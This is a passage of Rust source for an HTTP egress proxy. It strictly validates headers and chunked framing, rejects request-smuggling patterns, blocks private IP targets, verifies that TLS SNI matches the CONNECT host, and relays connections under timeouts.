                    | b'_' | b'`' | b'|' | b'~' | b'0'..=b'9' | b'A'..=b'Z' | b'a'..=b'z'
            )
        })
}

fn is_valid_request_target(target: &str) -> bool {
    !target.is_empty()
        && (target.starts_with('/') || target == "*")
        && !target.bytes().any(|b| b <= 0x20 || b == 0x7f)
}

fn sanitize_header_value(val: &str) -> Option<String> {
    if val.contains('\r') || val.contains('\n') || val.contains('\0') {
        return None;
    }
    Some(val.to_string())
}

fn is_valid_http_version(version: &str) -> bool {
    version == "HTTP/1.1" || version == "HTTP/1.0"
}

fn parse_strict_content_length(val: &str) -> std::result::Result<u64, ()> {
    let trimmed = val.trim_matches([' ', '\t']);
    if trimmed.is_empty() || !trimmed.bytes().all(|b| b.is_ascii_digit()) {
        return Err(());
    }
    trimmed.parse::<u64>().map_err(|_| ())
}

fn validate_chunked_only_te(val: &str) -> std::result::Result<(), ()> {
    let mut seen = false;
    for tok in val.split(',') {
        let t = tok.trim_matches([' ', '\t']);
        if t.is_empty() {
            return Err(());
        }
        if seen || !t.eq_ignore_ascii_case("chunked") {
            return Err(());
        }
        seen = true;
    }
    if seen { Ok(()) } else { Err(()) }
}

/// Parses and strictly validates a single incoming HTTP header line, rejecting embedded
/// `\r`, `\n`, `\0`, missing `:`, whitespace before `:`, or invalid RFC 9110 field-name characters.
fn parse_client_header_line(raw_line: &str) -> std::result::Result<(&str, &str), ()> {
    let line = strip_single_line_ending(raw_line);
    if line.contains('\r') || line.contains('\n') || line.contains('\0') {
        return Err(());
    }
    let (raw_name, raw_val) = line.split_once(':').ok_or(())?;
    // Strictly forbid leading/trailing whitespace around field-name (RFC 9112 §5.1).
    if !is_valid_header_name(raw_name) {
        return Err(());
    }
    let val = raw_val.trim_matches([' ', '\t']);
    Ok((raw_name, val))
}

fn is_standard_hop_by_hop_header(lname: &str) -> bool {
    matches!(
        lname,
        "connection"
            | "keep-alive"
            | "te"
            | "trailer"
            | "trailers"
            | "upgrade"
            | "proxy-connection"
    ) || lname.starts_with("proxy-")
}

fn is_forbidden_connection_option(token: &str) -> bool {
    matches!(token, "content-length" | "transfer-encoding" | "host")
}

struct ParsedHeaderMeta<'a> {
    headers: Vec<(&'a str, &'a str)>,
    hop_by_hop: Vec<String>,
    content_length: Option<u64>,
    is_chunked: bool,
    client_wants_close: bool,
}

fn parse_and_validate_headers<'a>(
    header_lines: &'a [String],
    http_version: &str,
) -> std::result::Result<ParsedHeaderMeta<'a>, ()> {
    if !is_valid_http_version(http_version) {
        return Err(());
    }
    let mut headers = Vec::with_capacity(header_lines.len());
    let mut hop_by_hop = Vec::new();
    let mut content_length: Option<u64> = None;
    let mut is_chunked = false;
    let mut host_count = 0usize;
    let mut client_wants_close = http_version == "HTTP/1.0";

    for raw in header_lines {
        let (name, val) = parse_client_header_line(raw)?;
        let lname = name.to_ascii_lowercase();
        if lname == "host" {
            host_count += 1;
            if host_count > 1 {
                return Err(());
            }
        } else if lname == "connection" {
            for tok in val.split(',') {
                let t = tok.trim().to_ascii_lowercase();
                if t.is_empty() {
                    continue;
                }
                // RFC 9110 §7.6.1 / smuggling defense: never allow `Connection:` to name
                // framing/critical headers (`content-length`, `transfer-encoding`, `host`) or
                // malformed tokens.
                if !is_valid_header_name(&t) || is_forbidden_connection_option(&t) {
                    return Err(());
                }
                if t == "close" {
                    client_wants_close = true;
                } else if t == "keep-alive" && http_version == "HTTP/1.0" {
                    client_wants_close = false;
                }
                hop_by_hop.push(t);
            }
        } else if lname == "content-length" {
            let parsed = parse_strict_content_length(val)?;
            if let Some(prev) = content_length
                && prev != parsed
            {
                return Err(());
            }
            content_length = Some(parsed);
        } else if lname == "transfer-encoding" {
            // Reject duplicate Transfer-Encoding headers and any non-`chunked` coding.
            if is_chunked {
                return Err(());
            }
            validate_chunked_only_te(val)?;
            is_chunked = true;
        }
        headers.push((name, val));
    }

    // RFC 9112 §6.3: reject messages containing BOTH Content-Length and Transfer-Encoding.
    if content_length.is_some() && is_chunked {
        return Err(());
    }

    Ok(ParsedHeaderMeta {
        headers,
        hop_by_hop,
        content_length,
        is_chunked,
        client_wants_close,
    })
}

async fn resolve_public_target(
    host: &str,
    port: u16,
    state: &ProxyState,
    tunnel_deadline: Instant,
) -> std::result::Result<Vec<SocketAddr>, &'static str> {
    #[cfg(test)]
    if !state.test_upstream_overrides.is_empty() {
        return Ok(state.test_upstream_overrides.clone());
    }
    #[cfg(test)]
    if let Some(override_addr) = state.test_upstream_override {
        return Ok(vec![override_addr]);
    }
    #[cfg(not(test))]
    let _ = state;

    let clean_host = normalize_fqdn_host(host);
    if clean_host.is_empty() {
        return Err("empty target host");
    }
    if let Ok(ip) = clean_host.parse::<IpAddr>() {
        if is_blocked_ip(ip) {
            return Err("blocked private or loopback IP");
        }
        return Ok(vec![SocketAddr::new(ip, port)]);
    }
    let Some(dns_timeout) =
        step_timeout(Duration::from_secs(CONNECT_TIMEOUT_SECS), tunnel_deadline)
    else {
        return Err("dns resolution timed out");
    };
    let addrs = match tokio::time::timeout(dns_timeout, lookup_host((clean_host, port))).await {
        Ok(Ok(addrs)) => addrs,
        Ok(Err(_)) => return Err("dns resolution failed"),
        Err(_) => return Err("dns resolution timed out"),
    };
    let mut validated = Vec::new();
    for addr in addrs {
        if is_blocked_ip(addr.ip()) {
            return Err("resolved to blocked private or loopback IP");
        }
        if !validated.contains(&addr) {
            validated.push(addr);
        }
    }
    if validated.is_empty() {
        return Err("no upstream addresses resolved");
    }
    Ok(validated)
}

async fn write_error_response_bounded<W: AsyncWrite + Unpin>(
    stream: &mut W,
    bytes: &[u8],
) -> std::io::Result<()> {
    match tokio::time::timeout(Duration::from_secs(HEADER_READ_TIMEOUT_SECS), async {
        stream.write_all(bytes).await?;
        stream.flush().await
    })
    .await
    {
        Ok(res) => res,
        Err(_) => Err(std::io::Error::new(
            std::io::ErrorKind::TimedOut,
            "timed out writing proxy error response",
        )),
    }
}

async fn send_forbidden<W: AsyncWrite + Unpin>(stream: &mut W, msg: &str) -> std::io::Result<()> {
    let body = format!("{msg}\n");
    let resp = format!(
        "HTTP/1.1 403 Forbidden\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    write_error_response_bounded(stream, resp.as_bytes()).await
}

async fn send_bad_request<W: AsyncWrite + Unpin>(stream: &mut W) -> std::io::Result<()> {
    write_error_response_bounded(
        stream,
        b"HTTP/1.1 400 Bad Request\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
    )
    .await
}

async fn send_bad_gateway<W: AsyncWrite + Unpin>(stream: &mut W) -> std::io::Result<()> {
    write_error_response_bounded(
        stream,
        b"HTTP/1.1 502 Bad Gateway\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
    )
    .await
}

async fn send_payload_too_large<W: AsyncWrite + Unpin>(stream: &mut W) -> std::io::Result<()> {
    write_error_response_bounded(
        stream,
        b"HTTP/1.1 413 Payload Too Large\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
    )
    .await
}

async fn send_proxy_auth_required<W: AsyncWrite + Unpin>(stream: &mut W) -> std::io::Result<()> {
    let body = "proxy authentication required\n";
    let resp = format!(
        "HTTP/1.1 407 Proxy Authentication Required\r\nProxy-Authenticate: Basic realm=\"kelson-egress\"\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    write_error_response_bounded(stream, resp.as_bytes()).await
}

async fn read_line_bounded<R: AsyncRead + Unpin>(
    reader: &mut BufReader<R>,
    max_bytes: usize,
) -> std::io::Result<Option<String>> {
    if max_bytes == 0 {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "HTTP line exceeds maximum byte limit",
        ));
    }
    let mut buf = Vec::new();
    loop {
        let available = reader.fill_buf().await?;
        if available.is_empty() {
            if buf.is_empty() {
                return Ok(None);
            }
            break;
        }
        if let Some(pos) = available.iter().position(|&b| b == b'\n') {
            let take = pos + 1;
            if buf.len().saturating_add(take) > max_bytes {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::InvalidData,
                    "HTTP line exceeds maximum byte limit",
                ));
            }
            buf.extend_from_slice(&available[..take]);
            reader.consume(take);
            break;
        }
        let avail_len = available.len();
        if buf.len().saturating_add(avail_len) > max_bytes {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidData,
                "HTTP line exceeds maximum byte limit",
            ));
        }
        buf.extend_from_slice(available);
        reader.consume(avail_len);
    }
    String::from_utf8(buf).map(Some).map_err(|_| {
        std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "invalid UTF-8 in HTTP line",
        )
    })
}

fn parse_chunk_size_line(size_line: &str) -> std::io::Result<usize> {
    let stripped = size_line.strip_suffix("\r\n").ok_or_else(|| {
        std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "chunk size line missing CRLF",
        )
    })?;
    if stripped.contains('\r') || stripped.contains('\n') || stripped.contains('\0') {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "invalid control character in chunk size line",
        ));
    }
    let size_part = stripped.split(';').next().unwrap_or("");
    let size_hex = size_part.trim_matches([' ', '\t']);
    if size_hex.is_empty() || !size_hex.bytes().all(|b| b.is_ascii_hexdigit()) {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "invalid chunk size",
        ));
    }
    usize::from_str_radix(size_hex, 16)
        .map_err(|_| std::io::Error::new(std::io::ErrorKind::InvalidData, "invalid chunk size"))
}

async fn read_header_lines<R: AsyncRead + Unpin>(
    reader: &mut BufReader<R>,
) -> std::io::Result<Option<Vec<String>>> {
    let mut lines = Vec::new();
    let mut total = 0usize;
    loop {
        let remaining = MAX_HEADER_BYTES.saturating_sub(total);
        if remaining == 0 {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidData,
                "proxy request headers too large",
            ));
        }
        let Some(line) = read_line_bounded(reader, remaining).await? else {
            if lines.is_empty() {
                return Ok(None);
            }
            return Err(std::io::Error::new(
                std::io::ErrorKind::UnexpectedEof,
                "truncated HTTP headers",
            ));
        };
        total = total.saturating_add(line.len());
        if total > MAX_HEADER_BYTES {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidData,
                "proxy request headers too large",
            ));
        }
        if line == "\r\n" || line == "\n" {
            if lines.is_empty() {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::InvalidData,
                    "empty HTTP header block",
                ));
            }
            break;
        }
        lines.push(line);
    }
    if lines.is_empty() {
        return Err(std::io::Error::new(
            std::io::ErrorKind::InvalidData,
            "empty HTTP header block",
        ));
    }
    Ok(Some(lines))
}

#[derive(Debug, PartialEq, Eq)]
enum ChunkedReadError {
    PayloadTooLarge,
    Malformed,
}

async fn read_exact_incremental<R: AsyncRead + Unpin>(
    reader: &mut BufReader<R>,
    out: &mut Vec<u8>,
    exact_len: usize,
) -> std::io::Result<()> {
    if exact_len == 0 {
        return Ok(());
    }
    let mut remaining = exact_len;
    let mut buf = vec![0u8; exact_len.min(BODY_READ_CHUNK_BYTES)];
    while remaining > 0 {
        let want = remaining.min(buf.len());
        let n = reader.read(&mut buf[..want]).await?;
        if n == 0 {
            return Err(std::io::Error::new(
                std::io::ErrorKind::UnexpectedEof,
                "unexpected EOF while reading HTTP body",
            ));
        }
        out.extend_from_slice(&buf[..n]);
        remaining -= n;
    }
    Ok(())
}

async fn read_chunked_body<R: AsyncRead + Unpin>(
    reader: &mut BufReader<R>,
    max_bytes: usize,
) -> std::result::Result<Vec<u8>, ChunkedReadError> {
    let mut out = Vec::new();
    loop {
        let Some(size_line) = read_line_bounded(reader, MAX_CHUNK_LINE_BYTES)
            .await
            .map_err(|_| ChunkedReadError::Malformed)?
        else {
            return Err(ChunkedReadError::Malformed);
        };
        let chunk_size =
            parse_chunk_size_line(&size_line).map_err(|_| ChunkedReadError::Malformed)?;
        if chunk_size == 0 {
            // Drain trailer lines up to MAX_TRAILER_BYTES until terminating CRLF line.
            let mut trailer_bytes = 0usize;
            loop {
                let rem = MAX_TRAILER_BYTES.saturating_sub(trailer_bytes);
                if rem == 0 {
                    return Err(ChunkedReadError::Malformed);
                }
                let Some(trailer) = read_line_bounded(reader, rem)
                    .await
                    .map_err(|_| ChunkedReadError::Malformed)?
                else {
                    return Err(ChunkedReadError::Malformed);
                };
                if !trailer.ends_with("\r\n") {
                    return Err(ChunkedReadError::Malformed);
                }
                trailer_bytes = trailer_bytes.saturating_add(trailer.len());
                if trailer == "\r\n" {
                    break;
                }
            }
            break;
        }
        if out.len().saturating_add(chunk_size) > max_bytes {
            return Err(ChunkedReadError::PayloadTooLarge);
        }
        read_exact_incremental(reader, &mut out, chunk_size)
            .await
            .map_err(|_| ChunkedReadError::Malformed)?;
        // Strictly validate trailing CRLF after chunk payload (RFC 9112 §7.1).
        let mut crlf = [0u8; 2];
        reader
            .read_exact(&mut crlf)
            .await
            .map_err(|_| ChunkedReadError::Malformed)?;
        if crlf != *b"\r\n" {
            return Err(ChunkedReadError::Malformed);
        }
    }
    Ok(out)
}

#[derive(Debug, PartialEq, Eq)]
enum ClientHelloError {
    TimeoutOrEof,
    Rejected(&'static str),
}

/// Parses a complete TLS Handshake `ClientHello` message (starting at the 4-byte Handshake header)
/// and extracts the RFC 6066 SNI `host_name` extension if present.
fn parse_tls_client_hello_sni(
    handshake_msg: &[u8],
) -> std::result::Result<Option<String>, &'static str> {
    if handshake_msg.len() < 4 || handshake_msg[0] != 0x01 {
        return Err("expected TLS ClientHello handshake message");
    }
    let body_len = ((handshake_msg[1] as usize) << 16)
        | ((handshake_msg[2] as usize) << 8)
        | (handshake_msg[3] as usize);
    if handshake_msg.len() < 4 + body_len {
        return Err("truncated TLS ClientHello body");
    }
    let body = &handshake_msg[4..4 + body_len];
    // client_version (2) + random (32) + session_id_len (1)
    if body.len() < 35 {
        return Err("malformed TLS ClientHello header");
    }
    let mut pos = 34usize;
    let sid_len = body[pos] as usize;
    pos += 1;
    if pos + sid_len + 2 > body.len() {
        return Err("truncated TLS ClientHello session_id");
    }
    pos += sid_len;

    let cipher_len = u16::from_be_bytes([body[pos], body[pos + 1]]) as usize;
    pos += 2;
    if cipher_len < 2 || !cipher_len.is_multiple_of(2) || pos + cipher_len + 1 > body.len() {
        return Err("malformed TLS ClientHello cipher_suites");
    }
    pos += cipher_len;

    let comp_len = body[pos] as usize;
    pos += 1;
    if comp_len == 0 || pos + comp_len > body.len() {
        return Err("malformed TLS ClientHello compression_methods");
    }
    pos += comp_len;

    if pos == body.len() {
        return Ok(None);
    }
    if pos + 2 > body.len() {
        return Err("truncated TLS ClientHello extensions length");
    }
    let exts_len = u16::from_be_bytes([body[pos], body[pos + 1]]) as usize;
    pos += 2;
    if pos + exts_len > body.len() {
        return Err("truncated TLS ClientHello extensions");
    }
    let exts_end = pos + exts_len;
    let mut found_sni_ext = false;
    let mut sni_host: Option<String> = None;

    while pos < exts_end {
        if pos + 4 > exts_end {
            return Err("truncated TLS extension header");
        }
        let ext_type = u16::from_be_bytes([body[pos], body[pos + 1]]);
        let ext_len = u16::from_be_bytes([body[pos + 2], body[pos + 3]]) as usize;
        pos += 4;
        if pos + ext_len > exts_end {
            return Err("truncated TLS extension payload");
        }
        let ext_data = &body[pos..pos + ext_len];
        pos += ext_len;

        if ext_type == 0x0000 {
            if found_sni_ext {
                return Err("duplicate TLS SNI extension");
            }
            found_sni_ext = true;
            if ext_data.len() < 2 {
                return Err("malformed TLS SNI extension");
            }
            let list_len = u16::from_be_bytes([ext_data[0], ext_data[1]]) as usize;
            if 2 + list_len != ext_data.len() {
                return Err("malformed TLS SNI server_name_list length");
            }
            let mut spos = 2usize;
            while spos < ext_data.len() {
                if spos + 3 > ext_data.len() {
                    return Err("truncated TLS SNI entry");
                }
                let name_type = ext_data[spos];
                let name_len =
                    u16::from_be_bytes([ext_data[spos + 1], ext_data[spos + 2]]) as usize;
                spos += 3;
                if spos + name_len > ext_data.len() {
                    return Err("truncated TLS SNI host_name");
                }
                let name_bytes = &ext_data[spos..spos + name_len];
                spos += name_len;
                if name_type == 0x00 {
                    if sni_host.is_some() {
                        return Err("duplicate TLS SNI host_name");
                    }
                    let Ok(name_str) = std::str::from_utf8(name_bytes) else {
                        return Err("non-UTF-8 TLS SNI host_name");
                    };
                    if name_str.is_empty()
                        || name_str
                            .bytes()
                            .any(|b| b <= 0x20 || b == 0x7f || b == b'/' || b == b'\\')
                    {
                        return Err("invalid TLS SNI host_name");
                    }
                    sni_host = Some(name_str.to_string());
                }
            }
        }
    }
    Ok(sni_host)
}

async fn read_and_verify_connect_client_hello(
    client: &mut TcpStream,
    buffered: Vec<u8>,
    expected_host: &str,
    timeout: Duration,
) -> std::result::Result<Vec<u8>, ClientHelloError> {
    let deadline = Instant::now() + timeout;
    let mut stream = PrefixedStream::new(buffered, client);
    let mut wire_bytes = Vec::new();
    let mut handshake_payload = Vec::new();
    let mut expected_handshake_total: Option<usize> = None;

    loop {
        let Some(rem) = deadline.checked_duration_since(Instant::now()) else {
            return Err(if wire_bytes.is_empty() {
                ClientHelloError::TimeoutOrEof
            } else {
                ClientHelloError::Rejected("timed out reading TLS ClientHello")
            });
        };
        let mut rec_hdr = [0u8; 5];
        match tokio::time::timeout(rem, stream.read_exact(&mut rec_hdr)).await {
            Ok(Ok(_)) => {}
            Ok(Err(e))
                if e.kind() == std::io::ErrorKind::UnexpectedEof && wire_bytes.is_empty() =>
            {
                return Err(ClientHelloError::TimeoutOrEof);
            }
            Ok(Err(_)) => {
                return Err(ClientHelloError::Rejected(
                    "truncated or closed before TLS ClientHello",
                ));
            }
            Err(_) => {
                return Err(if wire_bytes.is_empty() {
                    ClientHelloError::TimeoutOrEof
                } else {
                    ClientHelloError::Rejected("timed out reading TLS ClientHello")
                });
            }
        }

        // TLS Handshake record: content_type == 0x16, version 0x03 0x00..=0x04, len 1..=16384.
        let content_type = rec_hdr[0];
        let ver_major = rec_hdr[1];
        let ver_minor = rec_hdr[2];
        let rec_len = u16::from_be_bytes([rec_hdr[3], rec_hdr[4]]) as usize;
        if content_type != 0x16
            || ver_major != 0x03
            || ver_minor > 0x04
            || rec_len == 0
            || rec_len > 16_384
        {
            return Err(ClientHelloError::Rejected(
                "opaque CONNECT requires TLS ClientHello (non-TLS traffic rejected)",
            ));
        }
        if wire_bytes.len().saturating_add(5).saturating_add(rec_len) > MAX_CLIENT_HELLO_BYTES {
            return Err(ClientHelloError::Rejected(
                "TLS ClientHello exceeds maximum allowed size",
            ));
        }

        let Some(rem_body) = deadline.checked_duration_since(Instant::now()) else {
            return Err(ClientHelloError::Rejected(
                "timed out reading TLS ClientHello record",
            ));
        };
        let mut rec_body = vec![0u8; rec_len];
        match tokio::time::timeout(rem_body, stream.read_exact(&mut rec_body)).await {
            Ok(Ok(_)) => {}
            _ => {
                return Err(ClientHelloError::Rejected(
                    "truncated TLS ClientHello record",
                ));
            }
        }
        wire_bytes.extend_from_slice(&rec_hdr);
        wire_bytes.extend_from_slice(&rec_body);
        handshake_payload.extend_from_slice(&rec_body);

        if expected_handshake_total.is_none() && handshake_payload.len() >= 4 {
            if handshake_payload[0] != 0x01 {
                return Err(ClientHelloError::Rejected(
                    "first TLS handshake message must be ClientHello",
                ));
            }
            let body_len = ((handshake_payload[1] as usize) << 16)
                | ((handshake_payload[2] as usize) << 8)
                | (handshake_payload[3] as usize);
            let total = 4usize.saturating_add(body_len);
            if total > MAX_CLIENT_HELLO_BYTES {
                return Err(ClientHelloError::Rejected(
                    "TLS ClientHello handshake message exceeds limit",
                ));
            }
            expected_handshake_total = Some(total);
        }

        if let Some(total) = expected_handshake_total
            && handshake_payload.len() >= total
        {
            let sni = parse_tls_client_hello_sni(&handshake_payload[..total])
                .map_err(ClientHelloError::Rejected)?;
            let norm_expected = expected_host
                .trim()
                .trim_end_matches('.')
                .to_ascii_lowercase();
            if norm_expected.parse::<IpAddr>().is_ok() {
                if sni.is_some() {
                    return Err(ClientHelloError::Rejected(
                        "TLS SNI hostname is not permitted on IP CONNECT target",
                    ));
                }
            } else {
                let Some(actual_sni) = sni else {
                    return Err(ClientHelloError::Rejected(
                        "TLS ClientHello missing required SNI extension",
                    ));
                };
                let norm_sni = actual_sni.trim().trim_end_matches('.').to_ascii_lowercase();
                if norm_sni != norm_expected {
                    return Err(ClientHelloError::Rejected(
                        "TLS ClientHello SNI does not match CONNECT host",
                    ));
                }
            }
            let trailing = stream.remaining_prefix();
            if !trailing.is_empty() {
                wire_bytes.extend_from_slice(trailing);
            }
            return Ok(wire_bytes);
        }
    }
}

fn compute_attempt_timeout(remaining: Duration, left: u32) -> Duration {
    let left = left.max(1);
    let fair = remaining / left;
    let floor = Duration::from_millis(500);
    let budgeted = if remaining >= floor.saturating_mul(left) {
        fair.max(floor)
    } else {
        fair
    };
    budgeted.max(Duration::from_millis(1)).min(remaining)
}

async fn connect_upstream_with_timeout(
    addrs: &[SocketAddr],
    overall_timeout: Duration,
) -> Option<TcpStream> {
    if addrs.is_empty() || overall_timeout.is_zero() {
        return None;
    }
    let overall_deadline = Instant::now() + overall_timeout;
    for (idx, &addr) in addrs.iter().enumerate() {
        let Some(remaining) = overall_deadline.checked_duration_since(Instant::now()) else {
            break;
        };
        if remaining.is_zero() {
            break;
        }
        let left = (addrs.len() - idx) as u32;
        let attempt_timeout = compute_attempt_timeout(remaining, left);
        if let Ok(Ok(stream)) =
            tokio::time::timeout(attempt_timeout, TcpStream::connect(addr)).await
        {
            return Some(stream);
        }
    }
    None
}

async fn connect_upstream(addrs: &[SocketAddr], tunnel_deadline: Instant) -> Option<TcpStream> {
    let overall_timeout = step_timeout(Duration::from_secs(CONNECT_TIMEOUT_SECS), tunnel_deadline)?;
    connect_upstream_with_timeout(addrs, overall_timeout).await
}

async fn connect_upstream_tls(
    addrs: &[SocketAddr],
    host: &str,
    connector: &TlsConnector,
    tunnel_deadline: Instant,
) -> Option<tokio_rustls::client::TlsStream<TcpStream>> {
    let overall_timeout = step_timeout(Duration::from_secs(CONNECT_TIMEOUT_SECS), tunnel_deadline)?;
    connect_upstream_tls_with_timeout(addrs, host, connector, overall_timeout).await
}

async fn connect_upstream_tls_with_timeout(
    addrs: &[SocketAddr],
    host: &str,
    connector: &TlsConnector,
    overall_timeout: Duration,
) -> Option<tokio_rustls::client::TlsStream<TcpStream>> {
    let clean_host = normalize_fqdn_host(host);
    let server_name = ServerName::try_from(clean_host.to_string()).ok()?;
    if addrs.is_empty() || overall_timeout.is_zero() {
        return None;
    }
    let overall_deadline = Instant::now() + overall_timeout;
    for (idx, &addr) in addrs.iter().enumerate() {
        let Some(remaining) = overall_deadline.checked_duration_since(Instant::now()) else {
            break;
        };
        if remaining.is_zero() {
            break;
        }
        let left = (addrs.len() - idx) as u32;
        let attempt_timeout = compute_attempt_timeout(remaining, left);
        let attempt_deadline = Instant::now() + attempt_timeout;
        let tcp = match tokio::time::timeout(attempt_timeout, TcpStream::connect(addr)).await {
            Ok(Ok(s)) => s,
            _ => continue,
        };
        let Some(tls_rem) = attempt_deadline.checked_duration_since(Instant::now()) else {
            continue;
        };
        if tls_rem.is_zero() {
            continue;
        }
        if let Ok(Ok(tls)) =
            tokio::time::timeout(tls_rem, connector.connect(server_name.clone(), tcp)).await
        {
            return Some(tls);
        }
    }
    None
}

async fn copy_half_tracking<R, W>(
    mut src: R,
    mut dst: W,
    start: Instant,
    last_activity_ms: Arc<AtomicU64>,
) where
    R: tokio::io::AsyncRead + Unpin,
    W: tokio::io::AsyncWrite + Unpin,
{
    let mut buf = [0u8; 8192];
    loop {
        match src.read(&mut buf).await {
            Ok(0) | Err(_) => {
                let _ = dst.shutdown().await;
                break;
            }
            Ok(n) => {
                last_activity_ms.store(start.elapsed().as_millis() as u64, Ordering::Relaxed);
                if dst.write_all(&buf[..n]).await.is_err() {
                    break;
                }
                last_activity_ms.store(start.elapsed().as_millis() as u64, Ordering::Relaxed);
            }
        }
    }
}

async fn relay_with_timeouts<C, U>(
    client: C,
    upstream: U,
    idle_timeout: Duration,
    max_duration: Duration,
) where
    C: AsyncRead + AsyncWrite + Unpin,
    U: AsyncRead + AsyncWrite + Unpin,
{
    let start = Instant::now();
    let last_activity_ms = Arc::new(AtomicU64::new(0));
    let (cr, cw) = tokio::io::split(client);
    let (ur, uw) = tokio::io::split(upstream);

    let c2u = copy_half_tracking(cr, uw, start, Arc::clone(&last_activity_ms));
    let u2c = copy_half_tracking(ur, cw, start, Arc::clone(&last_activity_ms));

    let idle_watchdog = async {
        let idle_ms = idle_timeout.as_millis().max(1) as u64;
        loop {
            let now_ms = start.elapsed().as_millis() as u64;
            let last_ms = last_activity_ms.load(Ordering::Relaxed);
            let elapsed_idle = now_ms.saturating_sub(last_ms);
            if elapsed_idle >= idle_ms {
                break;
            }
            tokio::time::sleep(Duration::from_millis(idle_ms - elapsed_idle)).await;
        }
    };

    tokio::select! {
        _ = async { tokio::join!(c2u, u2c); } => {}
        _ = idle_watchdog => {}
        _ = tokio::time::sleep(max_duration) => {}
    }
}

async fn relay_response_only_with_timeouts<C, U>(
    client: C,
    upstream: U,
    idle_timeout: Duration,
    max_duration: Duration,
) where
    C: AsyncRead + AsyncWrite + Unpin,
    U: AsyncRead + AsyncWrite + Unpin,
{
    let start = Instant::now();
    let last_activity_ms = Arc::new(AtomicU64::new(0));
    let (_cr, cw) = tokio::io::split(client);
    let (ur, _uw) = tokio::io::split(upstream);
    let u2c = copy_half_tracking(ur, cw, start, Arc::clone(&last_activity_ms));

    let idle_watchdog = async {
        let idle_ms = idle_timeout.as_millis().max(1) as u64;
        loop {
            let now_ms = start.elapsed().as_millis() as u64;
            let last_ms = last_activity_ms.load(Ordering::Relaxed);
            let elapsed_idle = now_ms.saturating_sub(last_ms);
            if elapsed_idle >= idle_ms {
                break;
            }
            tokio::time::sleep(Duration::from_millis(idle_ms - elapsed_idle)).await;
        }
    };

    tokio::select! {
        _ = u2c => {}
        _ = idle_watchdog => {}
        _ = tokio::time::sleep(max_duration) => {}
    }
}

fn is_expect_100_continue(val: &str) -> bool {
    val.split(',')
        .any(|tok| tok.trim().eq_ignore_ascii_case("100-continue"))
}

fn headers_expect_100_continue(headers: &[(&str, &str)]) -> bool {
    headers
        .iter()
        .any(|(name, val)| name.eq_ignore_ascii_case("expect") && is_expect_100_continue(val))
}

fn format_hook_outbound_request(
    egress_req: &EgressHttpRequest,
    version: &str,
    canonical_host: &str,
    emit_content_length: bool,
) -> String {
    let mut outbound = format!(
        "{} {} {version}\r\nHost: {canonical_host}\r\nConnection: close\r\n",
        egress_req.method, egress_req.request_target
    );
    for (raw_name, raw_val) in &egress_req.headers {
        let trimmed_name = raw_name.trim();
        if !is_valid_header_name(trimmed_name) {
            continue;
        }
        let lname = trimmed_name.to_ascii_lowercase();
        // Client-declared `Connection:` hop-by-hop headers were already stripped before
        // `hook.on_http_request` ran. Only strip static framing / hop-by-hop headers here so an
        // untrusted client sending `Connection: Authorization` cannot strip hook-injected headers.
        if lname == "host"
            || lname == "content-length"
            || lname == "transfer-encoding"
            || (lname == "expect" && is_expect_100_continue(raw_val))
            || is_standard_hop_by_hop_header(&lname)
        {
            continue;
        }
        let Some(clean_val) = sanitize_header_value(raw_val.trim_start()) else {
            continue;
        };
        outbound.push_str(trimmed_name);
        outbound.push_str(": ");
        outbound.push_str(&clean_val);
        outbound.push_str("\r\n");
    }
    if emit_content_length {
        outbound.push_str(&format!("Content-Length: {}\r\n", egress_req.body.len()));
    }
    outbound.push_str("\r\n");
    outbound
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum OutboundBodyFraming {
    None,
    ContentLength(u64),
    Chunked,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum IncomingBodyFraming {
    None,
    ContentLength(u64),
    Chunked,
}

fn format_streaming_outbound_headers(
    hdrs: &EgressHttpHeaders,
    client_version: &str,
    canonical_host: &str,
    outbound_framing: OutboundBodyFraming,
) -> String {
    // RFC 9112 §6.1: `Transfer-Encoding: chunked` requires HTTP/1.1.
    let wire_version = if matches!(outbound_framing, OutboundBodyFraming::Chunked) {
        "HTTP/1.1"
    } else {
        client_version
    };
    let mut outbound = format!(
        "{} {} {wire_version}\r\nHost: {canonical_host}\r\nConnection: close\r\n",
        hdrs.method, hdrs.target
    );
    for (raw_name, raw_val) in &hdrs.headers {
        let trimmed_name = raw_name.trim();
        if !is_valid_header_name(trimmed_name) {
            continue;
        }
        let lname = trimmed_name.to_ascii_lowercase();
        if lname == "host"
            || lname == "content-length"
            || lname == "transfer-encoding"
            || (lname == "expect" && is_expect_100_continue(raw_val))
            || is_standard_hop_by_hop_header(&lname)
        {
            continue;
        }
        let Some(clean_val) = sanitize_header_value(raw_val.trim_start()) else {
            continue;
        };
        outbound.push_str(trimmed_name);
        outbound.push_str(": ");
        outbound.push_str(&clean_val);
        outbound.push_str("\r\n");
    }
    match outbound_framing {
        OutboundBodyFraming::None => {}
        OutboundBodyFraming::ContentLength(len) => {
            outbound.push_str(&format!("Content-Length: {len}\r\n"));
        }
        OutboundBodyFraming::Chunked => {
            outbound.push_str("Transfer-Encoding: chunked\r\n");
        }
    }
    outbound.push_str("\r\n");
    outbound
}

fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    let n = needle.len();
    if n == 0 || n > haystack.len() {
        return None;
    }
    let first = needle[0];
    let last_idx = n - 1;
    let last = needle[last_idx];
    let limit = haystack.len() - n;
    let mut i = 0usize;
    while i <= limit {
        let rel = haystack[i..=limit].iter().position(|&b| b == first)?;
        let pos = i + rel;
        if haystack[pos + last_idx] == last && &haystack[pos..pos + n] == needle {
            return Some(pos);
        }
        i = pos + 1;
    }
    None
}

